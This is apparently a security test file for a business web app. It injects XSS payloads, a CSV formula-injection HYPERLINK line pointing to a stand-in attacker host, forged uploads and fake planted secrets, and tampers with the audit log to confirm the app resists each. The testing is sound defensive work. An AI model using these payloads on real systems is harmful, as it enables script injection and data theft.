// Security hardening checks (round 4: SEC-03 .. SEC-09). Red team first: each check tries to break the rule
// the way an attacker would (hostile text through every form, a forged upload, a tampered audit log,
// repeated probing, a planted key) and fails the run on any leak.
import { readFileSync, mkdtempSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { execFileSync } from 'node:child_process';

// ---------- SEC-03 payloads ----------
const X = {
  attr: '"><img src=x onerror="window.__pwned=1">',
  script: '<script>window.__pwned=1</script>',
  js: 'javascript:window.__pwned=1',
  svg: "<svg/onload=window.__pwned=1>",
  quote: "' onmouseover='window.__pwned=1' x='",
};
const F = { link: '=HYPERLINK("http://evil.example/?x="&A1,"Click for invoice")', sum: '=1+1', plus: '+61 400 000 000', at: '@SUM(1+1)', minus: '-2+3' };
const ALL = Object.values(X).join(' ');

// Anything in the page that would run script: event-handler attributes, script tags in the app, javascript: URLs.
async function scan(page, where) {
  const bad = await page.evaluate(() => {
    const out = [];
    const roots = [document.querySelector('#view'), document.querySelector('#nav'), document.querySelector('#modal'), document.querySelector('#toast'), document.querySelector('.topbar')].filter(Boolean);
    for (const r of roots) for (const el of [r, ...r.querySelectorAll('*')]) {
      if (el.tagName === 'SCRIPT') out.push(`<script> in ${r.id || r.className}`);
      for (const a of el.attributes) {
        if (/^on/i.test(a.name)) out.push(`${el.tagName.toLowerCase()}[${a.name}="${a.value.slice(0, 40)}"]`);
        if (['href', 'src', 'action', 'formaction', 'xlink:href'].includes(a.name) && /^\s*(javascript|vbscript|data:text\/html)/i.test(a.value)) out.push(`${el.tagName.toLowerCase()}[${a.name}="${a.value.slice(0, 40)}"]`);
      }
    }
    return { out, pwned: !!window.__pwned };
  });
  if (bad.pwned || bad.out.length) throw new Error(`script injection on ${where}: ${bad.pwned ? 'window.__pwned set; ' : ''}${bad.out.slice(0, 3).join(', ')}`);
}

// RFC 4180 parser, good enough for the exports
function parseCsv(t) {
  const rows = []; let row = [], cell = '', q = false;
  t = t.replace(/^\uFEFF/, '').replace(/\r\n?/g, '\n');
  for (let i = 0; i < t.length; i++) { const c = t[i]; if (q) { if (c === '"' && t[i + 1] === '"') { cell += '"'; i++; } else if (c === '"') q = false; else cell += c; } else if (c === '"') q = true; else if (c === ',') { row.push(cell); cell = ''; } else if (c === '\n') { row.push(cell); rows.push(row); row = []; cell = ''; } else cell += c; }
  if (cell || row.length) { row.push(cell); rows.push(row); }
  return rows;
}
// A spreadsheet treats a cell starting with = + - @ (or tab / CR) as a formula. Plain numbers are fine.
const dangerous = c => /^[=+\-@\t\r]/.test(c) && !/^[+-]?\d+(\.\d+)?$/.test(c);

async function download(h, act, view) {
  if (view) await h.go(view);
  const [dl] = await Promise.all([h.page.waitForEvent('download', { timeout: 5000 }), h.page.locator(`[data-act="${act}"]`).first().click()]);
  return readFileSync(await dl.path(), 'utf8');
}

// ---------- SEC-05 file builders ----------
const PDF = Buffer.from('%PDF-1.7\n1 0 obj<<>>endobj\ntrailer<<>>\n%%EOF\n');
const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52, 0, 0, 0, 1, 0, 0, 0, 1, 8, 2, 0, 0, 0]);
const JPG = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46, 0x49, 0x46, 0, 1, 1, 0, 0, 1, 0, 1, 0, 0, 0xff, 0xd9]);
const EXE = Buffer.concat([Buffer.from('MZ'), Buffer.alloc(58), Buffer.from([0x80, 0, 0, 0]), Buffer.from('This program cannot be run in DOS mode.')]);

export default {
  'SEC-03': async h => {
    const popups = [];
    h.page.context().on('page', p => popups.push(p));
    await h.open('#/leads', 'owner');

    // 1. Public website form -> sandbox inbox (what EnquiryForm.astro writes), hostile in every free-text field.
    await h.page.evaluate(x => localStorage.setItem('rackvant-sandbox-inbox', JSON.stringify([{ name: x.script, email: 'web@hostile.example', company: `Web Co ${x.attr}`, location: `Geelong ${x.svg}`, service: 'Racking inspection', message: `${x.js} ${x.quote}`, utm_source: x.attr, utm_campaign: x.script, landing: x.js, at: new Date().toISOString() }])), X);
    await h.page.reload(); await h.page.waitForFunction(() => window.RV);

    // 2. Staff forms: new lead, new customer.
    await h.go('#/leads'); await h.act('new-lead');
    await h.submit({ company: `Lead Co ${X.attr}`, name: X.script, email: 'lead@hostile.example', location: `Ipswich ${X.svg}`, message: `${X.js} ${X.quote} ${F.link}` });
    await h.go('#/customers'); await h.act('new-customer');
    await h.submit({ name: F.sum, abn: '', industry: X.attr, contact: X.script, email: 'cust@hostile.example' });
    await h.go('#/customers'); await h.act('new-customer');
    await h.submit({ name: `Cust Co ${X.attr}`, abn: '', industry: X.js, contact: X.svg, email: 'cust2@hostile.example' });

    // 3. CSV import with formula payloads and markup.
    await h.go('#/import');
    await h.page.fill('#plt-csv', ['company,country,abn,nzbn,industry,contact,email,phone,role',
      `"${F.link.replace(/"/g, '""')}",AU,,,${F.at},"${X.attr.replace(/"/g, '""')}",csv1@hostile.example,${F.plus},${F.minus}`,
      `"Csv Co ${X.svg}",NZ,,,Retail,"${X.script}",csv2@hostile.example,,"${X.js}"`].join('\n'));
    await h.act('plt-import-check'); await h.act('plt-import-go');

    // 4. Document vault: hostile document name and file reference.
    await h.go('#/docs'); await h.act('plt-doc-add');
    await h.submit({ customer: 'C-001', site: '', type: 'Other', name: `Doc ${X.attr} ${X.script}`, file: `../../${X.svg}.pdf` });

    // 5. Inspection finding text -> report pop-up.
    await h.go('#/job/J-2003'); await h.act('job-return'); await h.submit({ why: `Check ${X.attr}` });
    await h.act('job-finding');
    const st0 = await h.state(), bay = st0.assets.find(a => a.siteId === st0.jobs.find(j => j.id === 'J-2003').siteId).id;
    await h.submit({ asset: bay, risk: 'amber', description: `Bent brace ${X.attr} ${X.script} ${X.svg}`, samplePhoto: true });
    await h.act('job-submit');
    await h.act('job-approve');

    let s = await h.state();
    h.assert(s.leads.some(l => l.company === `Web Co ${X.attr}`) && s.leads.some(l => l.company === `Lead Co ${X.attr}`), 'hostile leads were not stored (the forms must accept the text and render it safely)');
    h.assert(s.customers.some(c => c.name === F.sum) && s.customers.some(c => c.name === F.link), 'formula-named customers not stored');
    h.assert(s.jobs.find(j => j.id === 'J-2003').stage === 'approved', 'setup: report with hostile finding not approved');

    // 6. Customer role: support case; then the portal and their pages.
    await h.role('customer'); await h.go('#/cases'); await h.act('plt-case-new');
    await h.submit({ site: 'S-001', subject: `Case ${X.attr}`, detail: `${X.script} ${X.js}`, priority: 'normal' });
    for (const v of ['#/portal', '#/cases', '#/docs', '#/notifications']) { await h.go(v); await scan(h.page, `customer ${v}`); }
    s = await h.state();
    const cs = s.plt.cases.find(c => c.subject === `Case ${X.attr}`);
    h.assert(cs, 'customer case not stored');
    await h.go(`#/case/${cs.id}`); await scan(h.page, `customer case ${cs.id}`);
    h.assert((await h.view()).includes('<img src=x onerror'), 'payload not shown as plain text on the case page');

    // 7. Visitor booking with hostile details.
    await h.role('visitor'); await h.go('#/book');
    await h.page.locator('#view [data-act="book-slot"]').first().click();
    await h.submit({ name: X.script, email: 'visitor@hostile.example', company: `Visit Co ${X.attr}`, location: `Wetherill Park ${X.svg}`, message: X.js, consent: true });
    await scan(h.page, 'visitor booking confirmation');

    // 8. Owner walks every page in the sidebar, the hostile records, search and the report pop-up.
    await h.role('owner'); await h.go('#/dashboard');
    s = await h.state();
    const navs = await h.page.$$eval('#nav a[href^="#/"]', as => [...new Set(as.map(a => a.getAttribute('href')))]);
    h.assert(navs.length >= 20, `sidebar too small to be a real sweep (${navs.length})`);
    const recs = [...s.leads.filter(l => /hostile|Web Co|Lead Co|Visit Co/.test(l.email + l.company)).map(l => `#/lead/${l.id}`), ...s.customers.filter(c => c.name === F.sum || /Cust Co|Csv Co/.test(c.name) || c.name === F.link).map(c => `#/customer/${c.id}`), `#/case/${cs.id}`, '#/docs/C-001', '#/job/J-2003', `#/search/${encodeURIComponent('<img src=x onerror=window.__pwned=1>')}`, `#/search/${encodeURIComponent('Co')}`];
    for (const v of [...navs, ...recs]) { await h.page.evaluate(x => { location.hash = x; }, v); await h.page.waitForTimeout(25); await scan(h.page, `owner ${v}`); }
    await h.go('#/leads');
    h.assert((await h.view()).includes('"><img src=x onerror='), 'payload not visible as text on the leads page');

    await h.go('#/job/J-2003');
    const [pop] = await Promise.all([h.page.context().waitForEvent('page'), h.act('job-report')]);
    await pop.waitForLoadState('domcontentloaded');
    const rep = await pop.evaluate(() => ({ pwned: !!window.__pwned, imgs: [...document.querySelectorAll('img')].filter(i => i.hasAttribute('onerror')).length, scripts: document.querySelectorAll('script').length, text: document.body.innerText }));
    h.assert(!rep.pwned && !rep.imgs && !rep.scripts, `report pop-up runs injected script: ${JSON.stringify({ ...rep, text: undefined })}`);
    h.assert(rep.text.includes('<script>window.__pwned=1</script>'), 'hostile finding not shown as text in the report');
    for (const p of popups) h.assert(!(await p.evaluate(() => !!window.__pwned).catch(() => false)), 'a pop-up was pwned');

    // 9. CSV exports: formula cells neutralised with a leading apostrophe.
    const csvs = { audit: await download(h, 'plt-audit-csv', '#/audit'), customers: await download(h, 'plt-customers-csv', '#/import') };
    for (const [act, view] of [['inv-export', '#/inventory'], ['rep-export', '#/reports']]) { await h.go(view); if (await h.page.locator(`#view [data-act="${act}"]`).count()) csvs[act] = await download(h, act); }
    const cust = parseCsv(csvs.customers);
    const names = cust.map(r => r[0]);
    h.assert(names.includes(`'${F.sum}`) && names.includes(`'${F.link}`), `formula customer names not neutralised: ${names.filter(n => /HYPERLINK|1\+1/.test(n)).join(' | ')}`);
    h.assert(cust.some(r => r.includes(`'${F.plus}`) || r.includes(`'${F.minus}`) || r.includes(`'${F.at}`)), 'phone/role/industry formula cells not neutralised');
    h.assert(cust.some(r => r.includes(X.attr)), 'hostile text should survive the export as data');
    for (const [k, t] of Object.entries(csvs)) for (const [i, r] of parseCsv(t).entries()) for (const c of r) h.assert(!dangerous(c), `${k} CSV row ${i + 1} has a live formula cell: ${c.slice(0, 50)}`);
    h.assert(!(await h.page.evaluate(() => !!window.__pwned)), 'pwned');
  },

  'SEC-04': async h => {
    const out = h.node('node', ['--test', '--test-reporter=tap', 'cloudflare/test/edge-hardening.test.mjs']);
    const pass = Number(/# pass (\d+)/.exec(out)?.[1]), fail = Number(/# fail (\d+)/.exec(out)?.[1]);
    h.assert(pass >= 8 && fail === 0, `edge hardening tests: ${pass} pass, ${fail} fail`);
    for (const t of ['429', 'Retry-After', 'Turnstile', 'content type', '16 KB', 'origin', 'KV']) h.assert(out.includes(t), `edge hardening tests do not cover ${t}`);
    // The real functions use the limiter (not just the library).
    const src = readFileSync('cloudflare/functions/_lib/edge.js', 'utf8');
    h.assert(/export function createRateLimiter/.test(src) && /rateLimit\(/.test(src.slice(src.indexOf('export async function handleForm'))), 'handleForm does not call the rate limiter');
  },

  'SEC-05': async h => {
    await h.open('#/docs', 'owner');
    const before = (await h.state()).plt.docs.length;
    const upload = async (file, name = 'Upload test') => {
      await h.act('plt-doc-add');
      await h.page.locator('#modal[open]').waitFor();
      await h.page.locator('#modal input[type="file"][name="upload"]').setInputFiles(file);
      await h.page.locator('#modal [data-upload-state="ok"], #modal [data-upload-state="refused"]').waitFor();
      const verdict = await h.page.locator('#modal [data-upload-state]').getAttribute('data-upload-state');
      await h.fill({ customer: 'C-001', type: 'Other', name });
      await h.page.locator('#modal button[value="ok"]').click(); await h.page.waitForTimeout(80);
      const open = await h.page.locator('#modal[open]').count();
      if (open) await h.page.locator('#modal button[value="cancel"]').click();
      return { verdict, toast: await h.toastText().catch(() => ''), open };
    };
    // Good files are accepted, typed by their content, names cleaned.
    let r = await upload({ name: 'C:\\fakepath\\..\\..\\SWMS run\u0007B\u202e.pdf', mimeType: 'application/pdf', buffer: PDF }, 'Real SWMS');
    h.assert(r.verdict === 'ok' && !r.open, `PDF refused: ${r.toast}`);
    r = await upload({ name: 'photo.png', mimeType: 'image/png', buffer: PNG }, 'Bay photo');
    h.assert(r.verdict === 'ok', 'PNG refused');
    r = await upload({ name: 'site.jpg', mimeType: 'image/jpeg', buffer: JPG }, 'Site photo');
    h.assert(r.verdict === 'ok', 'JPEG refused');
    let s = await h.state();
    const pdf = s.plt.docs.find(d => d.name === 'Real SWMS');
    h.assert(pdf && pdf.upload?.kind === 'PDF' && pdf.upload.bytes === PDF.length && /^[0-9a-f]{64}$/.test(pdf.upload.sha256 || ''), `PDF metadata missing: ${JSON.stringify(pdf?.upload)}`);
    h.assert(!/[\\/\u0000-\u001f\u007f\u202e]/.test(pdf.file) && !pdf.file.includes('..') && /\.pdf$/.test(pdf.file), `filename not sanitised: ${JSON.stringify(pdf.file)}`);
    h.assert(s.plt.docs.find(d => d.name === 'Bay photo')?.upload?.kind === 'PNG' && s.plt.docs.find(d => d.name === 'Site photo')?.upload?.kind === 'JPEG', 'image types not detected');
    // Attacks: renamed executable, HTML pretending to be a PDF, wrong extension, oversize.
    const n0 = s.plt.docs.length;
    for (const [file, why] of [
      [{ name: 'invoice.pdf', mimeType: 'application/pdf', buffer: EXE }, 'executable'],
      [{ name: 'report.pdf', mimeType: 'application/pdf', buffer: Buffer.from('<html><script>window.__pwned=1</script></html>') }, 'not a PDF'],
      [{ name: 'photo.pdf', mimeType: 'application/pdf', buffer: PNG }, 'extension'],
      [{ name: 'big.pdf', mimeType: 'application/pdf', buffer: Buffer.concat([PDF, Buffer.alloc(10 * 1024 * 1024)]) }, '10 MB'],
      [{ name: 'macro.docm', mimeType: 'application/octet-stream', buffer: Buffer.from('PK\u0003\u0004 not really') }, 'not allowed'],
    ]) {
      r = await upload(file, `Attack ${why}`);
      h.assert(r.verdict === 'refused', `${file.name} (${why}) was not refused at selection`);
      h.assert(r.toast.toLowerCase().includes(why.toLowerCase()) || r.open, `${why}: no clear refusal (${r.toast})`);
    }
    s = await h.state();
    h.assert(s.plt.docs.length === n0 && !s.plt.docs.some(d => /^Attack/.test(d.name)), 'a refused upload was stored');
    h.assert(s.plt.audit.some(a => a.kind === 'security' && /executable/i.test(a.what)), 'refused executable not written to the security log');
    // Content shows in the vault with its checked type.
    await h.go('#/docs/C-001'); await h.see('Real SWMS'); await h.see('PDF · checked');
    h.assert(s.plt.docs.length === before + 3, 'unexpected document count');
  },

  'SEC-06': async h => {
    await h.open('#/audit', 'owner');
    // Make a few real changes so the chain has fresh entries.
    await h.go('#/leads'); await h.act('new-lead');
    await h.submit({ company: 'Chain Test Pty Ltd', name: 'Cam', email: 'cam@chain.example', location: 'Geelong VIC 3220' });
    await h.go('#/audit');
    await h.page.waitForFunction(() => window.RV.S.plt.audit.every(a => a.hash));
    await h.act('plt-audit-verify');
    await h.page.locator('#plt-chain[data-ok="true"]').waitFor();
    await h.page.waitForFunction(() => window.RV.S.plt.audit.every(a => a.hash));
    let s = await h.state();
    const n = s.plt.audit.length;
    h.assert(n >= 5 && s.plt.audit.every(a => /^[0-9a-f]{64}$/.test(a.hash) && typeof a.seq === 'number'), `audit entries are not SHA-256 sealed: ${JSON.stringify(s.plt.audit.find(a => !/^[0-9a-f]{64}$/.test(a.hash) || typeof a.seq !== 'number'))}`);
    // the chain really links: each entry's prev is the hash of the entry before it
    const chron = [...s.plt.audit].sort((a, b) => a.seq - b.seq);
    h.assert(chron.slice(1).every((e, i) => e.prev === chron[i].hash), 'entries are not linked');
    // Attacker edits one old entry directly in browser storage, between page loads.
    const target = chron[Math.floor(chron.length / 2)];
    await h.page.evaluate(id => { const raw = 'rackvant-playground-v1'; const st = JSON.parse(localStorage.getItem(raw)); const e = st.plt.audit.find(a => a.id === id); e.what = 'Nothing happened here'; e.who = 'Nobody'; localStorage.setItem(raw, JSON.stringify(st)); }, target.id);
    await h.page.reload(); await h.page.waitForFunction(() => window.RV && document.querySelector('#view')?.children.length);
    await h.go('#/audit'); await h.act('plt-audit-verify');
    await h.page.locator('#plt-chain[data-ok="false"]').waitFor();
    let t = await h.page.locator('#plt-chain').innerText();
    h.assert(t.includes(target.id) && /changed|edited/i.test(t), `edit not pinpointed: ${t}`);
    h.assert(await h.page.locator(`#plt-chain`).getAttribute('data-at') === target.id, 'wrong entry flagged');
    // Fresh state, then the attacker deletes an entry instead.
    await h.page.evaluate(() => { localStorage.clear(); });
    await h.page.reload(); await h.page.waitForFunction(() => window.RV && document.querySelector('#view')?.children.length);
    await h.go('#/audit'); await h.page.waitForFunction(() => window.RV.S.plt.audit.every(a => a.hash));
    s = await h.state();
    const c2 = [...s.plt.audit].sort((a, b) => a.seq - b.seq), gone = c2[Math.floor((c2.length - 1) / 2)];
    h.assert(c2.length >= 3 && gone.seq > 1, "setup: chain too short");
    await h.page.evaluate(id => { const k = 'rackvant-playground-v1'; const st = JSON.parse(localStorage.getItem(k)); st.plt.audit = st.plt.audit.filter(a => a.id !== id); localStorage.setItem(k, JSON.stringify(st)); }, gone.id);
    await h.page.reload(); await h.page.waitForFunction(() => window.RV && document.querySelector('#view')?.children.length);
    await h.go('#/audit'); await h.act('plt-audit-verify');
    await h.page.locator('#plt-chain[data-ok="false"]').waitFor();
    t = await h.page.locator('#plt-chain').innerText();
    h.assert(/missing|deleted/i.test(t) && t.includes(String(gone.seq)), `deletion not pinpointed: ${t}`);
    // Lawful redaction (privacy erasure) re-seals the chain and records that it did.
    await h.page.evaluate(() => { localStorage.clear(); });
    await h.page.reload(); await h.page.waitForFunction(() => window.RV && document.querySelector('#view')?.children.length);
    await h.go('#/privacy'); await h.page.fill('#plt-priv-email', 'grace@freshfoodco.example'); await h.act('plt-priv-find');
    await h.act('plt-priv-erase'); await h.submit({ reason: 'Asked to be forgotten', jurisdiction: 'AU', confirm: true });
    await h.go('#/audit'); await h.page.waitForFunction(() => window.RV.S.plt.audit.every(a => a.hash));
    await h.act('plt-audit-verify'); await h.page.locator('#plt-chain[data-ok="true"]').waitFor();
    s = await h.state();
    h.assert(s.plt.audit.some(a => /re-sealed/i.test(a.what) && /PR-/.test(a.what)), 'redaction re-seal not recorded');
  },

  'SEC-07': async h => {
    // Part 1: a customer probing other customers' records by URL.
    await h.open('#/portal', 'customer');
    let s = await h.state();
    const others = s.jobs.filter(j => j.customerId !== 'C-001').map(j => `#/job/${j.id}`).concat(s.plt.cases.filter(x => x.customerId !== 'C-001').map(x => `#/case/${x.id}`)).concat(s.assets.filter(a => s.sites.find(x => x.id === a.siteId)?.customerId !== 'C-001').slice(0, 3).map(a => `#/scan/${a.id}`)).slice(0, 6);
    h.assert(others.length === 6, 'setup');
    for (const u of others.slice(0, 4)) { await h.go(u); await h.see('Not available'); }
    s = await h.state();
    h.assert(!(s.sec?.incidents || []).length && !s.plt.notes.some(n => n.role === 'owner' && /security/i.test(n.text)), 'alert raised too early (4 attempts)');
    await h.go(others[4]); await h.see('Not available');
    s = await h.state();
    const inc = (s.sec?.incidents || [])[0];
    h.assert(inc && inc.attempts >= 5 && /customer/i.test(inc.role + inc.who) && inc.status === 'open', `no security incident after 5 denied attempts: ${JSON.stringify(s.sec)}`);
    h.assert(s.plt.notes.some(n => n.role === 'owner' && n.ref === inc.id && /denied|blocked/i.test(n.text)), 'owner not notified');
    // More attempts join the same incident instead of spamming.
    await h.go('#/portal'); await h.go(others[5]); await h.see('Not available');
    s = await h.state();
    h.assert(s.sec.incidents.length === 1, 'second incident opened inside the same window');
    // The customer cannot see the incident; the owner can, on the Security page.
    h.assert(!(await h.view()).includes(inc.id), 'customer sees the incident');
    await h.role('owner'); await h.go('#/security'); await h.see(inc.id); await h.see('Open incident');

    // Part 2: step-up for sensitive actions after 15 minutes idle.
    await h.page.clock.install();
    await h.page.clock.fastForward('16:00');
    await h.go('#/permissions'); await h.act('role-new');
    await h.page.locator('#modal[open] [name="stepup"]').waitFor();
    await h.submit({ stepup: 'owner?' });
    h.assert(await h.page.locator('#modal[open] [name="stepup"]').count() === 1, 'wrong confirmation accepted');
    s = await h.state(); h.assert(s.plt.audit.some(a => a.kind === 'security' && /step-up/i.test(a.what) && /failed|wrong/i.test(a.what)), 'failed step-up not logged');
    const biz = await h.page.locator('#modal[open] [data-stepup-word]').getAttribute('data-stepup-word');
    h.assert(biz && biz.length > 3, 'step-up does not say what to type');
    await h.submit({ stepup: biz });
    // The original action carries on: the role dialog opens.
    await h.submit({ label: 'Bookkeeper', m_whs: true });
    s = await h.state();
    h.assert(s.ppl?.roles?.some(r => r.label === 'Bookkeeper') || JSON.stringify(s).includes('Bookkeeper'), 'action did not run after step-up');
    // Within the grant: no second prompt.
    await h.go('#/permissions'); await h.act('role-toggle', '[data-mod="leave"]');
    h.assert(await h.page.locator('#modal[open] [name="stepup"]').count() === 0, 're-prompted inside the grant');
    // Idle again -> privacy erase asks again.
    await h.page.clock.fastForward('16:00');
    await h.go('#/privacy'); await h.page.fill('#plt-priv-email', 'grace@freshfoodco.example'); await h.act('plt-priv-find');
    await h.act('plt-priv-erase');
    h.assert(await h.page.locator('#modal[open] [name="stepup"]').count() === 1, 'privacy erase not stepped up after idle timeout');
    await h.page.locator('#modal button[value="cancel"]').click();
    s = await h.state(); h.assert(!s.plt.privacy.length, 'erase ran without step-up');
    // A forged write-off approval button is stepped up too.
    await h.page.evaluate(() => { const b = document.createElement('button'); b.dataset.act = 'invoice-writeoff-approve'; b.dataset.id = 'XI-0377'; b.textContent = 'x'; document.querySelector('#view').appendChild(b); });
    await h.page.locator('#view [data-act="invoice-writeoff-approve"]').click();
    h.assert(await h.page.locator('#modal[open] [name="stepup"]').count() === 1, 'write-off approval not stepped up');
  },

  'SEC-08': async h => {
    // The repo scan in the gate must be clean.
    let out;
    try { out = h.node('node', ['scripts/secrets-scan.mjs']); } catch (e) { throw new Error(`secrets scan failed: ${(e.stdout || e.message).slice(0, 300)}`); }
    h.assert(/files scanned/i.test(out) && /0 findings/.test(out), `unexpected scan output: ${out.slice(0, 200)}`);
    // Negative test: the scanner really catches planted keys (built at run time so this file stays clean).
    const dir = mkdtempSync(join(tmpdir(), 'rv-secrets-'));
    try {
      const k = (...p) => p.join('');
      writeFileSync(join(dir, 'config.js'), `const aws = "${k('AKIA', 'Z7Q2W4E6R8T0Y1U3')}";\nconst stripe = "${k('sk_', 'live_', '4eC39HqLyjWDarjtT1zdp7dc')}";\n`);
      writeFileSync(join(dir, 'notes.md'), `${k('-----BEGIN ', 'RSA PRIVATE KEY-----')}\nMIIBOgIBAAJBAKj34GkxFhD90vcNLYLInFEX6Ppy1tPf9Cnzj4p4WGeKLs1Pt8Qu\n${k('-----END ', 'RSA PRIVATE KEY-----')}\nAuthorization: Bearer ${k('eyJhbGciOiJIUzI1NiJ9', '.eyJzdWIiOiIxIn0.abcdefghijklmnopqrstuv')}\n`);
      writeFileSync(join(dir, 'env.txt'), `ANTHROPIC_API_KEY=${k('sk-ant-', 'api03-', 'Q'.repeat(40))}\nXERO_CLIENT_SECRET=${k('a1b2c3d4e5f6a7b8', 'c9d0e1f2a3b4c5d6', 'e7f8a9b0c1d2e3f4')}\n`);
      let code = 0, text = '';
      try { text = execFileSync('node', ['scripts/secrets-scan.mjs', `--root=${dir}`], { encoding: 'utf8', stdio: 'pipe' }); } catch (e) { code = e.status; text = String(e.stdout); }
      h.assert(code === 1, `scanner did not fail on planted keys (exit ${code})`);
      for (const kind of ['AWS access key', 'Stripe secret key', 'Private key', 'Bearer token', 'Anthropic API key', 'Hex secret']) h.assert(text.includes(kind), `scanner missed: ${kind}\n${text.slice(0, 400)}`);
      h.assert(!text.includes('4eC39HqLyjWDarjtT1zdp7dc'), 'scanner prints the full secret');
    } finally { rmSync(dir, { recursive: true, force: true }); }
    // Integration credentials only come from server-side env bindings.
    for (const f of ['cloudflare/functions/_lib/edge.js', 'cloudflare/functions/api/enquiry.js', 'cloudflare/functions/api/booking.js']) {
      const src = readFileSync(f, 'utf8');
      h.assert(!/(SECRET|TOKEN|KEY)\w*\s*[:=]\s*['"][^'"]{8,}/.test(src), `${f} hard-codes a credential`);
    }
    h.assert(/env\.TURNSTILE_SECRET_KEY/.test(readFileSync('cloudflare/functions/_lib/edge.js', 'utf8')), 'Turnstile secret not read from env');
  },

  'SEC-09': async h => {
    const out = h.node('node', ['--test', '--test-reporter=tap', 'cloudflare/test/headers.test.mjs']);
    const pass = Number(/# pass (\d+)/.exec(out)?.[1]), fail = Number(/# fail (\d+)/.exec(out)?.[1]);
    h.assert(pass >= 4 && fail === 0, `header tests: ${pass} pass, ${fail} fail`);
    const t = readFileSync('public/_headers', 'utf8');
    const csp = /Content-Security-Policy:\s*(.+)/.exec(t)?.[1] || '';
    h.assert(csp && !/unsafe-eval/.test(csp) && /frame-ancestors 'none'/.test(csp), 'CSP missing or allows eval');
    for (const k of ['Strict-Transport-Security: max-age=', 'Referrer-Policy:', 'Permissions-Policy:', 'X-Content-Type-Options: nosniff']) h.assert(t.includes(k), `missing ${k}`);
    // The playground still runs under that CSP (no eval, no new Function).
    await h.open('#/dashboard');
    const evalUse = await h.page.evaluate(async () => { const srcs = [...document.querySelectorAll('script[src]')].map(s => s.src); const mods = ['/playground/app.js', '/playground/ui.js', '/playground/data.js', '/playground/modules/index.js', '/playground/modules/trust.js', '/playground/modules/platform.js', '/playground/modules/money.js', '/playground/modules/people.js', '/playground/modules/growth.js']; const hits = []; for (const m of [...srcs, ...mods]) { const t = await (await fetch(m)).text(); if (/\beval\(|new Function\(/.test(t)) hits.push(m); } return hits; });
    h.assert(!evalUse.length, `eval used by ${evalUse.join(', ')}`);
  },
};
